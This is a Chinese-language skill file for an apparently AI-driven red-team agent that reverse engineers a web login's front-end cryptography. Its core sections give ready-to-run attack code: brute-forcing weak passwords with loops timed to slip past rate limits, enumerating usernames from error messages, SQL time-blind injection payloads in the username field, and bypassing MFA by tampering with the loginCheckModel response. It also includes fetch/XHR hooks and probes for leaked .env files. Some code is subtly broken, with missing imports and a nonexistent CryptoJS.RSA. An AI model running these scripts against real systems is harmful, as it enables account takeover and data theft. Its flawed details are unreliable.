# js-reverse-mcp · 前端逆向与动态 Hook 专项 Skill

> 全自动浏览器交互、动态拦截与JS逆向分析台。
> **硬核收录**：CryptoJS.MD5密钥派生 / DES-ECB-PKCS7密码加密 / BRE:前缀响应解密 / loginCheckModel MFA绕过

---

## 一、前端架构定位与指纹分析

### 1.1 技术栈快速定位

```javascript
// 判断Vue应用
typeof Vue !== 'undefined'
document.querySelector('[data-v-]')  // Vue单文件组件特征

// 判断React应用
typeof React !== 'undefined'
document.querySelector('[data-reactroot]')

// 判断Angular应用
typeof angular !== 'undefined'
injector = angular.element(document).injector()

// 判断Webpack打包
typeof __webpack_require__ !== 'undefined'
document.querySelector('script[src*="app"]')  // 查找打包后的JS

// 判断Element UI（Vue生态）
document.querySelector('.el-button')  // Element UI组件特征
```

### 1.2 核心组件与资源定位

```bash
# 查找Vue打包后的核心登录组件
grep -r "db-login\|login\|checkLogin" dist/static/js/

# 查找关键API端点
grep -r "checkLogin\|loginApi\|curDhgVersion" dist/

# 提取Webpack模块列表
# 在浏览器Console执行：
window.webpackJsonp  // 查看异步加载模块

# Source Map恢复原始代码（若有.map文件）
source-map-expand -o ./src dist/static/js/*.js.map
```

---

## 二、登录接口精准定位与加密机制逆向

### 2.1 核心端点与覆盖变量

```
目标端点：POST /checkLogin
Content-Type：multipart/form-data（注意：非标准JSON！）
全局开关：GET /sysGlobalParams/getGlobalParam
          → 响应体中 "password_is_encrypted": "1" 时强制启用前端加密

核心覆盖变量：
  window.checkLoginApi     ← 可覆盖的API地址变量
  window.curDhgVersion   ← 前端系统内部版本号（密钥因子之一）
```

### 2.2 密码加密矩阵（已实战复现 ✅）

```python
# Python 复现 DES-ECB-PKCS7 加密流程
import pyDes
import base64

def encrypt_password(username, password):
    """
    『极端特殊』填充控制：
    用户名若不是8的倍数，末尾自动填充空格至8的倍数，
    随后取前8字节作为DES密钥。
    """
    # Step1：用户名空格补齐
    padded_username = username.ljust(((len(username) + 7) // 8) * 8)
    des_key = padded_username[:8].encode('utf-8')  # 取前8字节

    # Step2：DES-ECB-PKCS7加密
    cipher = pyDes.des(des_key, pyDes.ECB, pad=None, padmode=pyDes.PAD_PKCS5)
    encrypted = cipher.encrypt(password.encode('utf-8'))

    # Step3：Base64输出
    return base64.b64encode(encrypted).decode('utf-8')

# 测试
# curl.exe -X POST http://target.com/checkLogin \
#   -F "username=admin" \
#   -F "password=$(python3 encrypt.py admin password123)"
```

```bash
# 使用 curl.exe 发起加密后的登录请求（实战命令模板）
curl.exe -X POST "http://target.com/checkLogin" \
  -H "User-Agent: Mozilla/5.0 ..." \
  -F "username=admin" \
  -F "password=BASE64_ENCRYPTED_PASSWORD_HERE"
```

---

## 三、【硬核】前端响应流解密机制（BRE: 前缀逆向）

### 3.1 密钥生成算法逆向

通过动态跟踪，捕获到前端处理加密响应时的**核心密钥生成逻辑**：

```javascript
// 摘自前端解密模块核心代码（已脱敏）
var key = CryptoJS.MD5(window.curDhgVersion + userAgent + url).toString().toUpperCase();
```

### 3.2 密钥生成因子拆解

| 因子 | 来源 | 获取方法 |
|------|------|----------|
| `window.curDhgVersion` | 前端硬编码内部版本号 | 浏览器Console直接读取 |
| `userAgent` | 当前浏览器UA字符串 | 必须与发送请求时的Headers严格一致 |
| `url` | 当前请求的API相对/绝对路径 | 从DevTools Network面板捕获 |

```python
# Python 本地重构解密过程
import hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt_bre_response(cur_dhg_version, user_agent, url, bre_ciphertext_b64):
    # Step1：重构密钥（与前端完全一致）
    key_material = f"{cur_dhg_version}{user_agent}{url}"
    key_hash = hashlib.md5(key_material.encode('utf-8')).hexdigest().upper()
    
    # Step2：AES解密（密钥长度取决于实现，通常为前16字节或全32字节）
    key = bytes.fromhex(key_hash)[:16]  # AES-128
    # key = bytes.fromhex(key_hash)        # AES-256（视实现而定）
    
    ciphertext = base64.b64decode(bre_ciphertext_b64)
    cipher = AES.new(key, AES.MODE_ECB)
    plaintext = cipher.decrypt(ciphertext)
    return unpad(plaintext, AES.block_size).decode('utf-8')

# 调用示例（需先去除 BRE: 前缀）
# bre_ciphertext = response_text.replace("BRE:", "")
# result = decrypt_bre_response(curDhgVersion, ua, url, bre_ciphertext)
```

### 3.3 业务配置感知

该加密行为由 `getInterfaceResponseConfig` 配置中指定的特殊响应字段触发。
**注意**：若标准登录响应（Login Response）中未观察到 `BRE:` 前缀，
说明登录本身采用另一套防御路径（即第三章的 DES-ECB-PKCS7 密码加密）。

---

## 四、【硬核】鉴权破局与组合利用

### 4.1 算法赋能下的批量弱口令探测

```python
# 本地批量加密 + curl 发起请求
import subprocess, base64, pyDes

TOP100_PASSWORDS = ["123456", "password", "admin123", "qwerty", ...]

def build_curl_command(username, encrypted_password):
    cmd = [
        "curl.exe", "-X", "POST", "http://target.com/checkLogin",
        "-F", f"username={username}",
        "-F", f"password={encrypted_password}",
        "-H", "User-Agent: Mozilla/5.0...",
        "-s", "-o", "/dev/null", "-w", "%{http_code}"
    ]
    return cmd

# 主循环（遵守限频规则：每10次间隔60秒）
count = 0
for pwd in TOP100_PASSWORDS:
    enc_pwd = encrypt_password("admin", pwd)
    cmd = build_curl_command("admin", enc_pwd)
    result = subprocess.run(cmd, capture_output=True, text=True)
    count += 1
    if count % 10 == 0:
        time.sleep(60)  # 强制休眠，对抗防刷策略
```

### 4.2 基于条件响应的用户枚举（User Enumeration）

```bash
# 观察后端对不同用户的响应差异
# 场景A：用户存在但密码错误 → 响应：{"code":400,"msg":"密码错误"}
# 场景B：用户不存在         → 响应：{"code":400,"msg":"用户不存在"}

# 利用：本地加密 + 批量枚举用户名
for user in $(cat userlist.txt); do
  enc_pwd=$(python3 encrypt.py "$user" "TestPass123!")
  curl -X POST http://target.com/checkLogin \
    -F "username=$user" -F "password=$enc_pwd" \
    -s | jq '.msg'
done
```

### 4.3 加密上下文中的SQL时间盲注测试

```bash
# 关键点：密码字段加密，但 username 字段仍以明文传输！
# 因此在 username 参数中直接注入时间盲注Payload：

# 测试Payload（注入到username参数）
admin' AND (SELECT COUNT(*) FROM users) > 0 AND SLEEP(5)--
admin' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin') = 'a' AND SLEEP(3)--

# 使用 curl 测试（username为明文，不受影响）
curl -X POST http://target.com/checkLogin \
  -F "username=admin' AND SLEEP(5)-- " \
  -F "password=ENCRYPTED_PASSWORD"
# 若响应时间 > 5秒 → 确认SQL注入存在
```

### 4.4 二次验证（MFA）逻辑状态劫持

```javascript
// 核心后门变量：loginCheckModel
// 响应体示例：
// {"code":200,"data":{"loginCheckModel":1,"token":"..."}}

// 绕过手法A：chrome-devtools-mcp 修改内存对象
// 1. 在DevTools Sources面板找到处理登录响应的JS函数
// 2. 在回调函数入口设置断点
// 3. 修改响应体：将 loginCheckModel 从 1 改为 0
// 4. 继续执行 → 绕过MFA，直入后台

// 绕过手法B：Burp Suite Match and Replace
// 在Proxy → Options → Match and Replace 中添加规则：
// Match: "loginCheckModel":1
// Replace: "loginCheckModel":0

// 绕过手法C：js-reverse-mcp 动态Hook
// 在页面加载后执行：
Object.defineProperty(window, 'loginCheckModel', {
  get() { return 0; },
  set(v) { console.log('MFA bypassed'); }
});
```

---

## 五、动态 Hook 与流量拦截技术

### 5.1 基于原生 `fetch` 与 `XMLHttpRequest` 的 Hook

```javascript
// Hook fetch
const originalFetch = window.fetch;
window.fetch = function(...args) {
    console.log('[Hook] Fetch URL:', args[0]);
    console.log('[Hook] Fetch Options:', args[1]);
    // 修改请求参数
    if (args[0].includes('checkLogin')) {
        args[1].body = args[1].body.replace(/loginCheckModel[^,]+/, 'loginCheckModel":0');
    }
    return originalFetch.apply(this, args).then(resp => {
        // 修改响应
        return resp.clone();
    });
};

// Hook XMLHttpRequest
const originalSend = XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.send = function(body) {
    console.log('[Hook] XHR Send:', body);
    // 修改发送数据
    if (body && body.includes('checkLogin')) {
        arguments[0] = body.replace(/password=[^&]+/, 'password=HACKED');
    }
    return originalSend.apply(this, arguments);
};
```

### 5.2 现代前端框架配置审计

```javascript
// Vue 配置泄露检查
window.__VUE_DEVTOOLS_GLOBAL_HOOK__.Vue
// 访问Vue实例内部数据
document.querySelector('[data-v-]').__vue__

// Webpack依赖与路由提取
// 在浏览器Console执行：
window.webpackChunkxxx  // 查看Webpack加载的模块列表
// 通过 js-reverse-mcp 自动提取全量路由

// .env / .config 文件泄露检查
fetch('/.env').then(r => r.text()).then(console.log)
fetch('/config.js').then(r => r.text()).then(console.log)
fetch('/static/config.json').then(r => r.text()).then(console.log)
```

---

## 六、JS 逆向检查清单

```
□ 是否已定位核心技术栈（Vue/React/Angular/Webpack）
□ 是否已找到核心登录组件与API端点
□ 是否已识别加密开关（password_is_encrypted）
□ 是否已复现密码加密算法（DES-ECB-PKCS7）
□ 是否已复现密钥派生逻辑（用户名空格补齐）
□ 是否已处理BRE:前缀响应解密（CryptoJS.MD5密钥）
□ 是否已监控loginCheckModel变量（MFA绕过）
□ 是否已Hook关键请求/响应函数
□ 是否已提取Vue/Webpack全量路由
□ 是否已归档逆向成果至 memory/07_auth/
```

---

## 七、速查表

| 逆向目标 | 关键定位方法 | 工具/命令 |
|----------|----------------|------------|
| 登录端点 | grep -r "checkLogin\|loginApi" | `grep -r "checkLogin" dist/js/` |
| 加密开关 | 抓包分析GET /sysGlobalParams | Burp Suite / Chrome DevTools |
| 密钥生成 | 搜索"CryptoJS.MD5" | DevTools Sources 全局搜索 |
| 密码加密 | 搜索"DES\|encrypt\|CryptoJS" | js-reverse-mcp 动态跟踪 |
| BRE解密 | 搜索"BRE:\|decrypt\|AES" | DevTools Console 执行片段 |
| MFA绕过 | 监控响应体loginCheckModel | Burp Match/Replace |
| Vue路由 | `window.__VUE__` | Vue DevTools 扩展 |
| Webpack模块 | `__webpack_require__` | Source Map 恢复 |

---

## 八、与其他 Skill 的协同

### 8.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **api-tester** | JS逆向提取API端点，api-tester进行批量测试 | 先通过本Skill从前端JS提取API端点，再通过api-tester进行越权测试 |
| **sqli-tester** | 逆向加密算法后，sqli-tester进行注入测试 | 当username参数明文传输时，直接调用sqli-tester进行SQL注入测试 |
| **chrome-devtools-mcp** | 提供动态执行环境，本Skill提供静态分析 | 先通过chrome-devtools-mcp捕获加密函数调用，再通过本Skill分析算法细节 |
| **pentest-workflow** | 本Skill作为Phase 1的预备模块 | 在侦察阶段结束后，立即执行前端逆向，为Phase 2测试做准备 |
| **memory** | 逆向成果录入knowledge base | 发现新的前端加密算法，录入 `03_vue/` 或 `09_misc/` |

### 8.2 典型工作流

```
[启动 Chrome 调试端口]
    ↓
[连接到 CDP / chrome-devtools-mcp]
    ↓
[定位核心登录组件（db-login）]
    ↓
[识别加密开关（password_is_encrypted）]
    ↓
[逆向密码加密算法（DES-ECB-PKCS7）]
    ↓
[逆向响应解密算法（CryptoJS.MD5密钥派生）]
    ↓
[生成本地加解密脚本（Python + curl.exe）]
    ↓
[切换到 api-tester 进行批量弱口令测试]
    ↓
[切换到 sqli-tester 进行SQL注入测试]
```

### 8.3 跨 Skill 调用示例

**场景：完整登录加密逆向 + 批量弱口令**

```python
# Step1：通过 chrome-devtools-mcp 捕获加密函数调用
# （参考 chrome-devtools-mcp/01_DevTools协议集成与内存Hook细则.md）

# Step2：生成本地加密脚本（已复现）
def encrypt_password(username, password):
    padded_username = username.ljust(((len(username) + 7) // 8) * 8)
    des_key = padded_username[:8].encode('utf-8')
    cipher = pyDes.des(des_key, pyDes.ECB, pad=None, padmode=pyDes.PAD_PKCS5)
    encrypted = cipher.encrypt(password.encode('utf-8'))
    return base64.b64encode(encrypted).decode('utf-8')

# Step3：批量弱口令测试（调用 api-tester 的循环规范）
TOP100 = ["123456", "password", "admin123", ...]
count = 0
for pwd in TOP100:
    enc_pwd = encrypt_password("admin", pwd)
    cmd = [
        "curl.exe", "-X", "POST", "http://target.com/checkLogin",
        "-F", f"username=admin",
        "-F", f"password={enc_pwd}",
        "-s", "-o", "/dev/null", "-w", "%{http_code}"
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)
    count += 1
    if count % 10 == 0:
        time.sleep(60)  # 遵守限频规则

# Step4：发现弱口令，归档至 memory/
# （参考 memory/01_知识库管理细则.md）
```

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System  
**状态**：✅ 已完成


---

## 九、JS逆向基础（新增·基于Src猎洞时刻）

### 9.1 断点调试基础

**断点调试核心**：无论是PHP、Java还是JS，断点调试都是通用的。

**操作步骤**：

```
1. 按 F12 打开 Chrome DevTools 控制台
2. 定位登录相关的 JS 文件（如 dbLogin.min.js）
3. 在关键代码行设置断点（点击行号）
4. 触发断点：点击登录按钮
5. 使用工具栏控制断点执行
```

**工具栏按钮功能**：

| 按钮 | 功能 | 说明 |
|------|------|------|
| 按钮1 | 继续执行 | 运行到下一个断点，若无断点则直接运行 |
| 按钮2 | 单步执行（不进入函数） | 逐行执行，不进入函数内部 |
| 按钮3 | 单步执行（进入函数） | 进入函数内部调试 |
| 按钮4 | 跳出函数 | 从当前函数跳出 |

---

### 9.2 作用域与变量查看

**作用域（Scope）**：查看当前断点处的所有变量值。

**查看方法**：

1. 在 DevTools 的 `Sources` 面板中，右侧有 `Scope` 窗口
2. 断点触发后，自动显示当前作用域的所有变量
3. 展开变量，查看具体值（如 `username`、`password`、`key`）

---

### 9.3 算法基础识别

**常见加密算法特征**：

| 算法 | 特征关键词 | 密钥长度 |
|--------|--------------|----------|
| **MD5** | `CryptoJS.MD5` | 32位哈希值 |
| **DES** | `CryptoJS.DES` | 8字节（64位） |
| **AES** | `CryptoJS.AES` | 16/24/32字节 |
| **RSA** | `CryptoJS.RSA` | 可变（通常1024/2048位） |

---

## 十、JSRPC 技术（新增·核心）

### 10.1 JSRPC 技术原理

**核心问题**：现代网站对抗强度越来越大，金融站点各种加解密。如果每次都需要逆向加密算法，还原加密算法非常麻烦。

**JSRPC 解决方案**：直接调用网站本身的加密方法，而不需要重新写 Python 代码进行还原！

**JSRPC 好处**：

1. 直接调用网站本身的加密方法（如 `encrypt(data)`）
2. 只需要传入 `data` 值，就能直接加密
3. 不再需要深入逆向，去找密钥、找偏移量
4. 熟练运用下，三分钟可以破解一个站点的加密

---

### 10.2 JSRPC 技术流程

```
[服务端]                    [客户端（浏览器）]
    ↓                           ↓
  提供 JSRPC 服务接口       注入 JSRPC 客户端代码
    ↓                           ↓
  收到客户端连接             连接到服务端
    ↓                           ↓
  提供调用接口               调用网站本身的加密/解密方法
    ↓                           ↓
  返回加密/解密结果         获取结果
```

---

### 10.3 JSRPC 实战案例

**场景**：站点登录包全加密，需要逆向加密算法。

**传统方法**：
1. 逆向加密算法（找密钥、找偏移量）
2. 还原加密算法（写 Python 代码）
3. 测试加密结果是否正确

**JSRPC 方法**：
1. 注入 JSRPC 客户端代码到目标页面
2. 连接到 JSRPC 服务端
3. 直接调用网站的 `encrypt(password)` 方法
4. 获取加密后的密码，直接用于登录

---

### 10.4 JSRPC 工具推荐

| 工具名 | 用途 | 下载地址 |
|--------|------|----------|
| **jsrpc** | JSRPC 框架（Python） | https://github.com/0xsdean/jsrpc |
| **sekiro-rpc** | JSRPC 框架（Java） | https://github.com/virjar/sekiro-rpc |
| **Appium** | 移动端 JSRPC | https://appium.io/ |

---

## 十一、JS逆向手动操作破解（新增）

### 11.1 JS逆向靶场推荐

| 靶场名 | 类型 | 地址 |
|--------|------|------|
| **encrypt-labs** | 登录加密逆向 | https://github.com/SwagXz/encrypt-labs |
| **CryptoJS 练手** | 各种加密算法 | 本地搭建（PHP Study） |
| **前端安全练手** | XSS、CSRF | https://xss.haozi.me/ |

---

### 11.2 手动破解流程

```
[目标：全加密登录包]
    ↓
[F12 打开 DevTools]
    ↓
[定位加密函数：搜索 encrypt / CryptoJS]
    ↓
[设置断点：在加密函数处设置断点]
    ↓
[触发断点：点击登录按钮]
    ↓
[查看变量：在 Scope 窗口查看 key、iv、data]
    ↓
[生成本地脚本：Python + CryptoJS]
    ↓
[验证脚本：使用 curl.exe 测试]
```

---

**版本**：v2.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System（基于 Src猎洞时刻 课程内容）  
**状态**：✅ 已完成（补充 JSRPC 技术、断点调试基础）  
